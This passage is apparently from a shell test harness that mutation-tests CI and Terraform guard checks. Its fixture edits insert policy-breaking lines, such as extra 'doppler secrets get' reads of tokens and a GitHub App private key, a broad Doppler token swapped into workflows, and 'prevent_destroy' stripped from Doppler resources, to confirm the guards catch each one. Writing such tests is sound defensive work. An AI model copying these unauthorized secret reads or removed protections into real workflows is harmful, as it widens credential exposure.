if mutate g7f-m4-tier-a-token "$MUTDIR/tree/.github/workflows/release.yml" 2 's/^          doppler-token: \$\{\{ secrets\.DOPPLER_TOKEN_INFRA_APP \}\}$/          doppler-token: ${{ secrets.DOPPLER_TOKEN }}/'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m4.tsv" ""
  mutant_red g7f-m4-tier-a-token wf_row "$T/mut/g7f-m4.tsv" "G7f:"
fi
MUTDIR="$(fixcopy g7f-m5)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m5-broad-token-bracket-spelling-narrow-default "$MUTDIR/tree/.github/workflows/release.yml" 2 "s/^          doppler-token: \\$\\{\\{ secrets\\.DOPPLER_TOKEN_INFRA_APP \\}\\}\$/          doppler-token: \\$\\{\\{ secrets['DOPPLER_TOKEN_INFRA_PRIVILEGED'] \\}\\}/"; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m5.tsv" ""
  mutant_red g7f-m5-broad-token-bracket-spelling-narrow-default wf_row "$T/mut/g7f-m5.tsv" "G7f:"
fi
MUTDIR="$(fixcopy g7f-m6)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m6-inline-app-key-read "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          PEM=$(doppler secrets get GITHUB_INFRA_APP_PRIVATE_KEY --plain --project soleur-infra-app --config prd)'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m6.tsv" ""
  mutant_red g7f-m6-inline-app-key-read wf_row "$T/mut/g7f-m6.tsv" "G7f:"
fi
# ── clause-isolated rows (review #9453): each pins ONE G7f clause through the `clauses=[...]` the row detail
# lists, and a clause a second one could also catch is told apart by naming the one that must NOT fire. Every
# mutant below keeps the rest of the tree compliant, so only its own clause is available to catch it.
# M2b' -- a third read of another name whose project IS "$DOPPLER_SOURCE": only the read-COUNT clause sees it
# (M2b hard-codes the project, so the per-read argv clause catches that one too and hides a deleted count clause).
MUTDIR="$(fixcopy g7f-m2bp)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m2bp-third-read-via-source-variable "$MUTDIR/$G7F_COMP" 1 '/^        PEM=\$\(/a\        X=$(doppler secrets get HCLOUD_TOKEN --plain --project "$DOPPLER_SOURCE" --config prd 2>/dev/null)'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m2bp.tsv" ""
  mutant_red g7f-m2bp-third-read-via-source-variable wf_clause "$T/mut/g7f-m2bp.tsv" "G7f:" read-count read-argv
fi
# M2c -- exactly two App-value reads, but the project is hard-coded: only the per-read argv clause sees it.
MUTDIR="$(fixcopy g7f-m2c)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m2c-two-reads-hard-coded-project "$MUTDIR/$G7F_COMP" 4 's/--project "\$DOPPLER_SOURCE"/--project soleur-infra-app/'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m2c.tsv" ""
  mutant_red g7f-m2c-two-reads-hard-coded-project wf_clause "$T/mut/g7f-m2c.tsv" "G7f:" read-argv read-count
fi
# M-run -- a `doppler run` (not `secrets get`) line in the composite: the `|run` alternative of the read regex.
MUTDIR="$(fixcopy g7f-mrun)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-mrun-doppler-run-in-composite "$MUTDIR/$G7F_COMP" 1 '/^        PEM=\$\(/a\        doppler run --project "$DOPPLER_SOURCE" --config prd -- true'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-mrun.tsv" ""
  mutant_red g7f-mrun-doppler-run-in-composite wf_clause "$T/mut/g7f-mrun.tsv" "G7f:" read-count read-argv
fi
# M-run2 -- the same read with global flags before the subcommand (`doppler --project ... run`): the anchored
# `run` still sees it, so narrowing the regex to `doppler run` alone cannot pass.
MUTDIR="$(fixcopy g7f-mrun2)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-mrun2-doppler-flags-then-run "$MUTDIR/$G7F_COMP" 1 '/^        PEM=\$\(/a\        doppler --project "$DOPPLER_SOURCE" --config prd run -- true'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-mrun2.tsv" ""
  mutant_red g7f-mrun2-doppler-flags-then-run wf_clause "$T/mut/g7f-mrun2.tsv" "G7f:" read-count read-argv
fi
# M-run3 -- the same read with a global flag whose quoted value contains a space (`--token "$(cat f)" run`): the
# old one-word-per-flag anchor missed it, so a third, unpinned read went unseen.
MUTDIR="$(fixcopy g7f-mrun3)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-mrun3-doppler-spaced-flag-value-then-run "$MUTDIR/$G7F_COMP" 1 '/^        PEM=\$\(/a\        doppler --token "$(cat /dev/null)" --project "$DOPPLER_SOURCE" --config prd run -- true'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-mrun3.tsv" ""
  mutant_red g7f-mrun3-doppler-spaced-flag-value-then-run wf_clause "$T/mut/g7f-mrun3.tsv" "G7f:" read-count read-argv
fi
# M-env -- the DOPPLER_SOURCE env mapping hard-wired to the broad literal: default, allow-list and both reads
# still look compliant, so only the env-map clause sees it.
MUTDIR="$(fixcopy g7f-menv)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-menv-source-env-hard-wired "$MUTDIR/$G7F_COMP" 2 's/^        DOPPLER_SOURCE: \$\{\{ inputs\.doppler-project \}\}$/        DOPPLER_SOURCE: soleur-infra-privileged/'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-menv.tsv" ""
  mutant_red g7f-menv-source-env-hard-wired wf_clause "$T/mut/g7f-menv.tsv" "G7f:" env-map read-argv
fi
# M-wrongtok -- the broad shape (explicit broad project, in the loader job) with the NARROW token.
MUTDIR="$(fixcopy g7f-mwrongtok)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-mwrongtok-broad-project-narrow-token "$MUTDIR/tree/.github/workflows/marketplace-verify.yml" 2 's/^          doppler-token: \$\{\{ secrets\.DOPPLER_TOKEN_INFRA_PRIVILEGED \}\}$/          doppler-token: ${{ secrets.DOPPLER_TOKEN_INFRA_APP }}/'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-mwrongtok.tsv" ""
  mutant_red g7f-mwrongtok-broad-project-narrow-token wf_clause "$T/mut/g7f-mwrongtok.tsv" "G7f:" caller-shape loader
fi
# M-remote / M-dotdot -- the compliant narrow caller, with the composite named by its remote spelling and by a
# `..` path: neither matches the `./.github/actions/<dir>` mapping the other census rows use, so only the
# spelling clause (G7f resolves both to the composite and refuses a non-canonical form) sees them.
MUTDIR="$(fixcopy g7f-mremote)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-mremote-remote-spelling "$MUTDIR/tree/.github/workflows/release.yml" 2 's#^        uses: \./\.github/actions/mint-infra-app-token$#        uses: jikig-ai/soleur/.github/actions/mint-infra-app-token@main#'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-mremote.tsv" ""
  mutant_red g7f-mremote-remote-spelling wf_clause "$T/mut/g7f-mremote.tsv" "G7f:" spelling caller-shape
fi
MUTDIR="$(fixcopy g7f-mdotdot)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-mdotdot-dot-dot-spelling "$MUTDIR/tree/.github/workflows/release.yml" 2 's#^        uses: \./\.github/actions/mint-infra-app-token$#        uses: ./.github/actions/../actions/mint-infra-app-token#'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-mdotdot.tsv" ""
  mutant_red g7f-mdotdot-dot-dot-spelling wf_clause "$T/mut/g7f-mdotdot.tsv" "G7f:" spelling caller-shape
fi
# M-wrapper -- a NEW composite action whose own `runs.steps` call the mint composite (the caller loop used to
# walk only `jobs.*.steps`, so a wrapper forwarding the broad project and an `inputs.*` token was invisible).
MUTDIR="$(fixcopy g7f-mwrapper)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-wrap" || { printf 'FAIL SETUP: g7f-mwrapper dir\n' >&2; exit 1; }
cat > "$MUTDIR/tree/.github/actions/zz-wrap/action.yml" <<'EOF'
name: "Wrapper (fixture)"
description: "fixture composite that wraps the mint composite"
inputs:
  tok:
    required: true
runs:
  using: composite
  steps:
    - name: Mint through the wrapper
      uses: ./.github/actions/mint-infra-app-token
      with:
        doppler-token: ${{ inputs.tok }}
        doppler-project: soleur-infra-privileged
        installation-id: "166065653"
EOF
if fixture_written g7f-mwrapper-composite-wraps-the-mint "$MUTDIR/tree/.github/actions/zz-wrap/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g7f-mwrapper.tsv" ""
  mutant_red g7f-mwrapper-composite-wraps-the-mint wf_clause "$T/mut/g7f-mwrapper.tsv" "G7f:" wrapper spelling
fi
# M7 -- the empty tree (no caller, no composite): "0 scanned" must not pass. It reds through the
# composite-missing clause AND the caller-count clause; it does not measure the live-tree 3-caller pin.
MUTANTS_RUN=$((MUTANTS_RUN + 1))
mutant_red g7f-m7-empty-tree wf_row "$T/empty-gh.tsv" "G7f:"
# H2 (must-PASS, non-canonical): the composite mentions the broad project and a would-be extra read ONLY in
# comments; the loader-calling caller lists its `with:` keys in a different order and spells the broad token
# with whitespace around the dot; the release caller spells the narrow token the same way. (The bracket
# spelling is not usable here: G1e bans `secrets[...]` repo-wide, so a bracket-spelled caller reds that row.)
# All of it is compliant, so G7f AND every other census row must stay GREEN (a guard that rejects
# everything also reds every mutant above).
MUTDIR="$(fixcopy g7f-h2)"; assert_fixture_dir "$MUTDIR"
python3 - "$MUTDIR/$G7F_COMP" <<'PY' || { printf 'FAIL SETUP: g7f-h2 composite\n' >&2; exit 1; }
import sys
p = sys.argv[1]
s = open(p).read()
old = '        set -euo pipefail\n'
assert s.count(old) == 1
cmt = ('        # the broad project soleur-infra-privileged is the second allowed source\n'
       '        # doppler secrets get HCLOUD_TOKEN --plain --project soleur-infra-privileged --config prd\n')
open(p, "w").write(s.replace(old, old + cmt, 1))
PY
printf 'name: fixture marketplace verify (reordered keys, spaced spelling)\non: workflow_dispatch\njobs:\n  verify:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - name: Mint\n        uses: ./.github/actions/mint-infra-app-token\n        with:\n          installation-id: "166065653"\n          doppler-project: soleur-infra-privileged\n          doppler-token: ${{ secrets . DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n' > "$MUTDIR/tree/.github/workflows/marketplace-verify.yml"
sed -i -E "s/^          doppler-token: \\$\\{\\{ secrets\\.DOPPLER_TOKEN_INFRA_APP \\}\\}\$/          doppler-token: \\$\\{\\{ secrets . DOPPLER_TOKEN_INFRA_APP \\}\\}/" "$MUTDIR/tree/.github/workflows/release.yml"
fixcensus "$MUTDIR" "$T/mut/g7f-h2.tsv" ""
if grep -q 'secrets \. DOPPLER_TOKEN_INFRA_APP' "$MUTDIR/tree/.github/workflows/release.yml" \
   && grep -q '^ok	G7f:' "$T/mut/g7f-h2.tsv" && [ -z "$(awk -F'\t' '$1 != "ok"' "$T/mut/g7f-h2.tsv")" ]; then
  pass "M-g7f-h2-must-pass: G7f and every other census row stay GREEN on a compliant tree with comment-only mentions, reordered with: keys and spaced spellings"
else
  fail "M-g7f-h2-must-pass: a compliant non-canonical tree reds a census row" "$(awk -F'\t' '$1 != "ok"' "$T/mut/g7f-h2.tsv" | cut -c1-240)"
fi
# H3 (must-PASS): prose that merely contains the English word "run" on a line starting with `doppler` is not a
# read. The composite gets a CLI-presence check whose message says "run the install step"; the read regex used to
# match the bare word and red read-count and read-argv on it. The real `doppler run` rows (M-run, M-run2) still red.
MUTDIR="$(fixcopy g7f-h3)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-h3-prose-run-in-composite "$MUTDIR/$G7F_COMP" 1 '/^        set -euo pipefail$/a\        doppler --version >/dev/null 2>\&1 || { echo "::error::doppler CLI missing; run the install step"; exit 1; }'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-h3.tsv" ""
  if grep -q '^        doppler --version' "$MUTDIR/$G7F_COMP" && grep -q '^ok	G7f:' "$T/mut/g7f-h3.tsv" \
     && [ -z "$(awk -F'\t' '$1 != "ok"' "$T/mut/g7f-h3.tsv")" ]; then
    pass "M-g7f-h3-must-pass: G7f and every other census row stay GREEN when the composite carries prose containing the word run on a doppler line"
  else
    fail "M-g7f-h3-must-pass: prose containing the word run reds a census row" "$(awk -F'\t' '$1 != "ok"' "$T/mut/g7f-h3.tsv" | cut -c1-240)"
  fi
fi
# H4 (must-PASS): a release caller that spells the narrow token in lowercase names the same secret (secret names
# are case-insensitive at GitHub), so G7f accepts it; it used to refuse it as an unnamed token.
MUTDIR="$(fixcopy g7f-h4)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-h4-lowercase-narrow-token "$MUTDIR/tree/.github/workflows/release.yml" 2 's/^          doppler-token: \$\{\{ secrets\.DOPPLER_TOKEN_INFRA_APP \}\}$/          doppler-token: ${{ secrets.doppler_token_infra_app }}/'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-h4.tsv" ""
  if grep -q 'secrets\.doppler_token_infra_app' "$MUTDIR/tree/.github/workflows/release.yml" && grep -q '^ok	G7f:' "$T/mut/g7f-h4.tsv"; then
    pass "M-g7f-h4-must-pass: G7f accepts the narrow token spelled in lowercase (secret names are case-insensitive)"
  else
    fail "M-g7f-h4-must-pass: G7f refuses the lowercase narrow token" "$(awk -F'\t' '$1 != "ok"' "$T/mut/g7f-h4.tsv" | cut -c1-240)"
  fi
fi
# G7 row PRESENCE (a count floor cannot tell a renamed or dropped row from a duplicated one), as G6h2 does for Guard 6.
G7_ROW_IDS="G7c G7c2 G7d G7e G7f G7i G7k"
g7_present() { rows_present "$1" "$G7_ROW_IDS"; }
if g7_present "$T/live.tsv" && g7_present "$T/control.tsv"; then
  pass "G7h2: every named G7 row id ($G7_ROW_IDS) is present in the live and the control census"
else
  fail "G7h2: a named G7 row id is missing from the live or the control census"
fi
grep -v "$(printf '\tG7d: ')" "$T/control.tsv" > "$T/mut/g7h2.tsv"
if [ "$(grep -c . "$T/mut/g7h2.tsv")" -eq "$(( $(grep -c . "$T/control.tsv") - 1 ))" ]; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g7h2-row-missing: exactly one G7 row (G7d) removed from a copy of the control TSV"
  mutant_red g7h2-row-missing g7_present "$T/mut/g7h2.tsv"
else
  fail "M-g7h2-row-missing: the removal did not land on exactly one line"
fi

# H1 (#9321): the same presence check, with G7f removed from a copy of the control TSV.
grep -v "$(printf '\tG7f: ')" "$T/control.tsv" > "$T/mut/g7h2-f.tsv"
if [ "$(grep -c . "$T/mut/g7h2-f.tsv")" -eq "$(( $(grep -c . "$T/control.tsv") - 1 ))" ]; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g7h2-g7f-row-missing: exactly one G7 row (G7f) removed from a copy of the control TSV"
  mutant_red g7h2-g7f-row-missing g7_present "$T/mut/g7h2-f.tsv"
else
  fail "M-g7h2-g7f-row-missing: the removal did not land on exactly one line"
fi

# ── #13623-A G7k mutants: every G7 project's doppler_project and doppler_environment carry prevent_destroy ──
# Each mutant is pinned to its CAUSE (the member or the missing type named in G7k's detail), so a G7k that reds
# for some other reason cannot pass a row. Rows 1-6 are Guard 4's mutation matrix in the plan.
# shellcheck disable=SC2317,SC2329  # invoked indirectly through mutant_red
g7k_red_because() { # <tsv> <detail substring> — 1 only when G7k is present, not ok, and its detail names the cause
  [ -s "$1" ] || { printf 'UNRESOLVED: census TSV %s is missing or empty\n' "$1" >&2; return 2; }
  awk -F'\t' -v w="$2" 'index($2, "G7k:") == 1 && $1 != "ok" && index($3, w) > 0 { f = 1 } END { exit f ? 1 : 0 }' "$1"
}
G7K_R2="apps/web-platform/infra/r2-account-tokens-project.tf"
G7K_DC="apps/web-platform/infra/deploy-channel-environment.tf"
G7K_R2_ENV='/^resource "doppler_environment" "r2_account_tokens_prd"/,/^}/'
# 1 -- the new environment loses prevent_destroy.
MUTDIR="$(fixcopy g7k-1)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-env-prevent-destroy-dropped "$MUTDIR/tree/$G7K_R2" 1 "${G7K_R2_ENV}{/^    prevent_destroy = true\$/d}"; then
  fixcensus "$MUTDIR" "$T/mut/g7k-1.tsv" ""
  mutant_red g7k-r2-env-prevent-destroy-dropped g7k_red_because "$T/mut/g7k-1.tsv" "doppler_environment.r2_account_tokens_prd (soleur-r2-account-tokens) has no lifecycle"
fi
# 2 -- an EXISTING member (deploy-channel's environment) loses it: the row covers every G7 project, not only the new one.
MUTDIR="$(fixcopy g7k-2)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-dc-env-prevent-destroy-dropped "$MUTDIR/tree/$G7K_DC" 1 '/^resource "doppler_environment" "deploy_channel_prd"/,/^}/{/^    prevent_destroy = true$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g7k-2.tsv" ""
  mutant_red g7k-dc-env-prevent-destroy-dropped g7k_red_because "$T/mut/g7k-2.tsv" "doppler_environment.deploy_channel_prd (soleur-deploy-channel) has no lifecycle"
fi
# 3 -- `prevent_destroy = false` on the new project.
MUTDIR="$(fixcopy g7k-3)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-project-prevent-destroy-false "$MUTDIR/tree/$G7K_R2" 2 '/^resource "doppler_project" "r2_account_tokens"/,/^}/s/^(    prevent_destroy = )true$/\1false/'; then
  fixcensus "$MUTDIR" "$T/mut/g7k-3.tsv" ""
  mutant_red g7k-r2-project-prevent-destroy-false g7k_red_because "$T/mut/g7k-3.tsv" "doppler_project.r2_account_tokens (soleur-r2-account-tokens) has no lifecycle"
fi
# 4 -- the real line removed and a commented copy added in its place. The landing is asserted INSIDE the targeted
# lifecycle block (one commented line there, no live one), and the project block's live line is left alone, so the
# verdict cannot come from a mutation that merely changed the file somewhere else.
MUTDIR="$(fixcopy g7k-4)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-env-prevent-destroy-only-in-comment "$MUTDIR/tree/$G7K_R2" 2 "${G7K_R2_ENV}s/^(    )prevent_destroy = true\$/\\1# prevent_destroy = true/"; then
  if awk '/^resource "doppler_environment" "r2_account_tokens_prd"/ { r = 1 } r && /^  lifecycle \{$/ { l = 1 }
          r && l && /^    # prevent_destroy = true$/ { c++ } r && l && /^    prevent_destroy = true$/ { u++ }
          r && l && /^  \}$/ { l = 0 } r && /^\}$/ { r = 0 } END { exit (c == 1 && u == 0) ? 0 : 1 }' "$MUTDIR/tree/$G7K_R2" \
     && [ "$(grep -c '^    prevent_destroy = true$' "$MUTDIR/tree/$G7K_R2")" -eq 1 ]; then
    pass "M-g7k-r2-env-prevent-destroy-only-in-comment: both edits landed inside the environment's lifecycle block; the project's live line is intact"
    fixcensus "$MUTDIR" "$T/mut/g7k-4.tsv" ""
    mutant_red g7k-r2-env-prevent-destroy-only-in-comment g7k_red_because "$T/mut/g7k-4.tsv" "doppler_environment.r2_account_tokens_prd (soleur-r2-account-tokens) has no lifecycle"
  else
    fail "M-g7k-r2-env-prevent-destroy-only-in-comment: the edits did not land inside the targeted lifecycle block"
  fi
fi
# 5 -- the resolver's own dispatch: the project literal no longer matches, so it resolves 0 members. Per-project
# presence (row 6's clause) is what reds it; a quantifier over the resolved members alone would be vacuously green.
MUTDIR="$(fixcopy g7k-5)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-resolves-no-member "$MUTDIR/tree/$G7K_R2" 2 's/"soleur-r2-account-tokens"/"soleur-r2-account-tokens-x"/'; then
  fixcensus "$MUTDIR" "$T/mut/g7k-5.tsv" ""
  mutant_red g7k-r2-resolves-no-member g7k_red_because "$T/mut/g7k-5.tsv" "soleur-r2-account-tokens resolves no doppler_project"
fi
# 6 -- the new environment deleted and a second (protected) environment added to deploy-channel, so the TOTAL member
# count stays 6. Per-project presence reds it; a total count would not.
MUTDIR="$(fixcopy g7k-6)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-env-deleted "$MUTDIR/tree/$G7K_R2" 8 "${G7K_R2_ENV}d"; then
  printf 'resource "doppler_environment" "deploy_channel_stg" {\n  project = doppler_project.deploy_channel.name\n  slug    = "stg"\n  name    = "Staging"\n  lifecycle {\n    prevent_destroy = true\n  }\n}\n' >> "$MUTDIR/tree/$G7K_DC"
  _g7k6="$(cat "$MUTDIR/tree/apps/web-platform/infra/infra-app-project.tf" "$MUTDIR/tree/$G7K_DC" "$MUTDIR/tree/$G7K_R2" | grep -cE '^resource "doppler_(project|environment)" ')"
  if [ "$(grep -c '^resource "doppler_environment" ' "$MUTDIR/tree/$G7K_DC")" -eq 2 ] && [ "$_g7k6" -eq 6 ]; then
    MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g7k-dc-second-env-added: deploy-channel carries two environments and the carriers' member total stays 6"
    fixcensus "$MUTDIR" "$T/mut/g7k-6.tsv" ""
    mutant_red g7k-r2-env-deleted-count-unchanged g7k_red_because "$T/mut/g7k-6.tsv" "soleur-r2-account-tokens resolves no doppler_environment"
  else
    fail "M-g7k-dc-second-env-added: the second environment did not land (envs in deploy-channel / member total = $_g7k6)"
  fi
fi
# (#13627 review) 7-10: what the row could not see before its bodies were scrubbed and its member set widened.
# 7 -- a `{` inside the project's description, with the project's prevent_destroy removed. Unscrubbed, the stray
# brace carried the project's body into the environment block and borrowed ITS lifecycle.
MUTDIR="$(fixcopy g7k-7)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-project-brace-in-string "$MUTDIR/tree/$G7K_R2" 3 '/^resource "doppler_project" "r2_account_tokens"/,/^}/{s/^(  description = ")/\1see {issue /;/^    prevent_destroy = true$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g7k-7.tsv" ""
  mutant_red g7k-r2-project-brace-in-string g7k_red_because "$T/mut/g7k-7.tsv" "doppler_project.r2_account_tokens (soleur-r2-account-tokens) has no lifecycle"
fi
# 8 -- the environment's real prevent_destroy removed and the same text carried by a heredoc attribute.
MUTDIR="$(fixcopy g7k-8)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-env-prevent-destroy-in-heredoc "$MUTDIR/tree/$G7K_R2" 5 "${G7K_R2_ENV}{s/^  name    = \"Production\"\$/  name    = <<EOT\\n  lifecycle {\\n    prevent_destroy = true\\n  }\\nEOT/;/^    prevent_destroy = true\$/d}"; then
  fixcensus "$MUTDIR" "$T/mut/g7k-8.tsv" ""
  mutant_red g7k-r2-env-prevent-destroy-in-heredoc g7k_red_because "$T/mut/g7k-8.tsv" "doppler_environment.r2_account_tokens_prd (soleur-r2-account-tokens) has no lifecycle"
fi
# 9 -- a second environment whose project is a local: it cannot be resolved to a project, so it is refused.
MUTDIR="$(fixcopy g7k-9)"; assert_fixture_dir "$MUTDIR"
printf 'locals {\n  r2 = "soleur-r2-account-tokens"\n}\n\nresource "doppler_environment" "r2_account_tokens_stg" {\n  project = local.r2\n  slug    = "stg"\n  name    = "Staging"\n}\n' >> "$MUTDIR/tree/$G7K_R2"
if grep -q '^  project = local.r2$' "$MUTDIR/tree/$G7K_R2"; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g7k-env-project-via-local: an environment naming its project through a local added"
  fixcensus "$MUTDIR" "$T/mut/g7k-9.tsv" ""
  mutant_red g7k-env-project-via-local g7k_red_because "$T/mut/g7k-9.tsv" "doppler_environment.r2_account_tokens_stg project is not a literal"
else
  fail "M-g7k-env-project-via-local: the environment did not land"
fi
# 10 -- an unprotected doppler_config on the new project (a branch config holds owner-entered values too).
MUTDIR="$(fixcopy g7k-10)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_config" "r2_account_tokens_prd_branch" {\n  project     = doppler_project.r2_account_tokens.name\n  environment = doppler_environment.r2_account_tokens_prd.slug\n  name        = "prd_branch"\n}\n' >> "$MUTDIR/tree/$G7K_R2"
if grep -q '^resource "doppler_config" "r2_account_tokens_prd_branch"' "$MUTDIR/tree/$G7K_R2"; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g7k-config-unprotected: an unprotected doppler_config on the r2 project added"
  fixcensus "$MUTDIR" "$T/mut/g7k-10.tsv" ""
  mutant_red g7k-config-unprotected g7k_red_because "$T/mut/g7k-10.tsv" "doppler_config.r2_account_tokens_prd_branch (soleur-r2-account-tokens) has no lifecycle"
else
  fail "M-g7k-config-unprotected: the config did not land"
fi
# 11 -- a `{` the scrub cannot blank (a quote nested in an interpolation) and the project's prevent_destroy removed.
MUTDIR="$(fixcopy g7k-11)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-r2-project-brace-in-interpolation "$MUTDIR/tree/$G7K_R2" 3 '/^resource "doppler_project" "r2_account_tokens"/,/^}/{s/^(  description = ")/\1${"{"} /;/^    prevent_destroy = true$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g7k-11.tsv" ""
  mutant_red g7k-r2-project-brace-in-interpolation g7k_red_because "$T/mut/g7k-11.tsv" "doppler_project.r2_account_tokens (soleur-r2-account-tokens) body runs into the next top-level block"
fi
# 12 (#13719) -- the runtime App project's retired-key config loses prevent_destroy.
MUTDIR="$(fixcopy g7k-12)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-runtime-config-unprotected "$MUTDIR/tree/apps/web-platform/infra/github-app-runtime-project.tf" 1 '/^resource "doppler_config" "github_app_runtime_prd_retired"/,/^}/{/^    prevent_destroy = true$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g7k-12.tsv" ""
  mutant_red g7k-runtime-config-unprotected g7k_red_because "$T/mut/g7k-12.tsv" "doppler_config.github_app_runtime_prd_retired (soleur-github-app) has no lifecycle { prevent_destroy = true }"
fi
# Harness MUST-RED: the fixture carrier of the new project missing, so G7c reads the project as undeclared.
MUTDIR="$(fixcopy g7k-h1)"; assert_fixture_dir "$MUTDIR"
rm -f "$MUTDIR/tree/$G7K_R2"
if [ ! -e "$MUTDIR/tree/$G7K_R2" ] && [ -s "$FIX/tree/$G7K_R2" ]; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g7k-h1-carrier-missing: the r2-account-tokens fixture carrier removed from a pristine copy"
  fixcensus "$MUTDIR" "$T/mut/g7k-h1.tsv" ""
  mutant_red g7k-h1-carrier-missing wf_row "$T/mut/g7k-h1.tsv" "G7c:"
else
  fail "M-g7k-h1-carrier-missing: the carrier removal did not land"
fi
# Harness MUST-PASS: prevent_destroy after a create_before_destroy line in the same lifecycle block, and a
# github_repository_environment (no prevent_destroy, as in the real deploy-channel-environment.tf) beside the
# narrow carrier. G7k quantifies over doppler_project/doppler_environment/doppler_config only, so it stays GREEN.
MUTDIR="$(fixcopy g7k-h2)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-h2-create-before-destroy-first "$MUTDIR/tree/$G7K_R2" 1 "${G7K_R2_ENV}s/^(    )prevent_destroy = true\$/\\1create_before_destroy = true\\n\\1prevent_destroy = true/"; then
  printf 'resource "github_repository_environment" "deploy_channel" {\n  repository  = "soleur"\n  environment = "deploy-channel"\n}\n' >> "$MUTDIR/tree/$G7K_DC"
  # (#13627 fix round) the compliant twins of mutants 9 and 10: a protected environment whose project is a
  # plain literal, and a protected doppler_config. A checker refusing every literal or every config reds here.
  printf 'resource "doppler_environment" "r2_literal" {\n  project = "soleur-r2-account-tokens"\n  slug    = "stg"\n  name    = "stg"\n\n  lifecycle {\n    prevent_destroy = true\n  }\n}\n\nresource "doppler_config" "r2_prd_branch" {\n  project     = doppler_project.r2_account_tokens.name\n  environment = doppler_environment.r2_account_tokens_prd.slug\n  name        = "prd_branch"\n\n  lifecycle {\n    prevent_destroy = true\n  }\n}\n' >> "$MUTDIR/tree/$G7K_R2"
  if grep -q '^resource "github_repository_environment" "deploy_channel"' "$MUTDIR/tree/$G7K_DC" \
     && grep -q '^resource "doppler_config" "r2_prd_branch"' "$MUTDIR/tree/$G7K_R2"; then
    MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g7k-h2-github-environment-beside: an unprotected github_repository_environment added to the deploy-channel carrier"
    fixcensus "$MUTDIR" "$T/mut/g7k-h2.tsv" ""
    if awk -F'\t' 'index($2, "G7k:") == 1 && $1 == "ok" { k = 1 } END { exit k ? 0 : 1 }' "$T/mut/g7k-h2.tsv"; then
      pass "M-g7k-h2-must-pass: G7k stays GREEN on prevent_destroy after create_before_destroy, an unprotected non-Doppler resource, a literal-project environment and a protected doppler_config"
    else
      fail "M-g7k-h2-must-pass: G7k reds a compliant input" "$(grep -F 'G7k:' "$T/mut/g7k-h2.tsv" | cut -c1-240)"
    fi
  else
    fail "M-g7k-h2-github-environment-beside: the github_repository_environment did not land"
  fi
fi

# ── #9294 deploy-channel mutants: the second G7 project and the G7i narrow arm ────────
# Each row proves a clause or a project membership binds: a stateful resource on the new
# project (G7c), a CI mint naming it (G7d), a cross-project reference (G7e), and the
# three narrow-arm limbs (G7i). Without these, widening the guard's literals could have
# shipped untested on exactly the project the whole change exists to protect.
MUTDIR="$(fixcopy g7c-dc)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_secret" "dc_leak" {\n  project = doppler_project.deploy_channel.name\n  config  = "prd"\n  name    = "X"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-dc.tf"
if fixture_written g7c-dc-secret-on-project "$MUTDIR/tree/apps/web-platform/infra/zz-dc.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-dc.tsv" ""
  mutant_red g7c-dc-secret-on-project wf_row "$T/mut/g7c-dc.tsv" "G7c:"
fi

MUTDIR="$(fixcopy g7d-dc)"; assert_fixture_dir "$MUTDIR"
